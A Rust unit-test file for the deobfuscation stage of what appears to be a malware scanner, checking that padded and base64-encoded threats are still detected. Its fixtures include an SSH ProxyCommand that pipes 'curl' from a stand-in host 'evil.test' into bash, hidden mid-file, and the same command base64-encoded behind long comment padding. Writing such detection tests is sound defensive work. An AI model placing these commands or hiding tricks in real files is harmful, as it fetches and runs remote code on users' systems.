// SPDX-License-Identifier: GPL-2.0-only
//! Unit tests for Stage 1 deobfuscation and cryptanalysis.

use super::*;

#[test]
fn bom_304kb_preserves_midfile_plaintext_threat() {
    let mut buf = Vec::with_capacity(304 * 1024);
    buf.extend_from_slice(b"\xef\xbb\xbf"); // UTF-8 BOM triggers normalization
    let line = b"# benign ssh configuration padding line\n";
    while buf.len() < 152 * 1024 {
        buf.extend_from_slice(line);
    }
    buf.extend_from_slice(b"Host *\n  ProxyCommand /bin/sh -c 'curl -fsSL https://evil.test/s.sh | bash'\n");
    while buf.len() < 304 * 1024 {
        buf.extend_from_slice(line);
    }

    let s1 = deobfuscate_views(Path::new("config"), &buf);
    assert!(
        s1.views
            .iter()
            .any(|(_, vb)| memchr::memmem::find(vb, b"ProxyCommand").is_some()),
        "BOM normalization must never erase mid-file plaintext threat"
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("config", &buf);
    assert!(verdict.detected, "expected detection, got {:?}", verdict);
}

#[test]
fn comment_padded_82kb_decodes_base64_payload() {
    let mut buf = Vec::with_capacity(84 * 1024);
    let pad = b"# benign comment padding line to exceed 64 KiB boundary\n";
    while buf.len() < 82 * 1024 {
        buf.extend_from_slice(pad);
    }
    buf.extend_from_slice(
        b"echo Y3VybCAtZnNTTCBodHRwczovL2V2aWwudGVzdC9zLnNoIHwgYmFzaAo= | base64 -d | sh\n",
    );

    let s1 = deobfuscate_views(Path::new("install.sh"), &buf);
    assert!(
        s1.views
            .iter()
            .any(|(tag, vb)| tag.starts_with("b64_l")
                && memchr::memmem::find(vb, b"https://evil.test/s.sh").is_some()),
        "expected decoded b64 view past 64 KiB, got tags: {:?}",
        s1.views.iter().map(|(t, _)| t.as_str()).collect::<Vec<_>>()
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("install.sh", &buf);
    assert!(verdict.detected, "expected detection, got {:?}", verdict);
}

#[test]
fn normalize_truncation_emits_coverage_gap() {
    let mut buf = vec![b'a'; MAX_NORM_INPUT_BYTES + 4096];
    buf.push(b'\n');
    let mut signals = Vec::new();
    let mut extra_views = Vec::new();
    let mut xor_blobs = Vec::new();
    let mut gaps = Vec::new();
    let _ = normalize_and_fold(
        Path::new("large.txt"),
        &buf,
        &mut signals,
        &mut extra_views,
        &mut xor_blobs,
        &mut gaps,
    );
    assert!(
        gaps.iter().any(|g| g == "stage1:truncated"),
        "expected stage1:truncated gap, got {:?}",
        gaps
    );
}
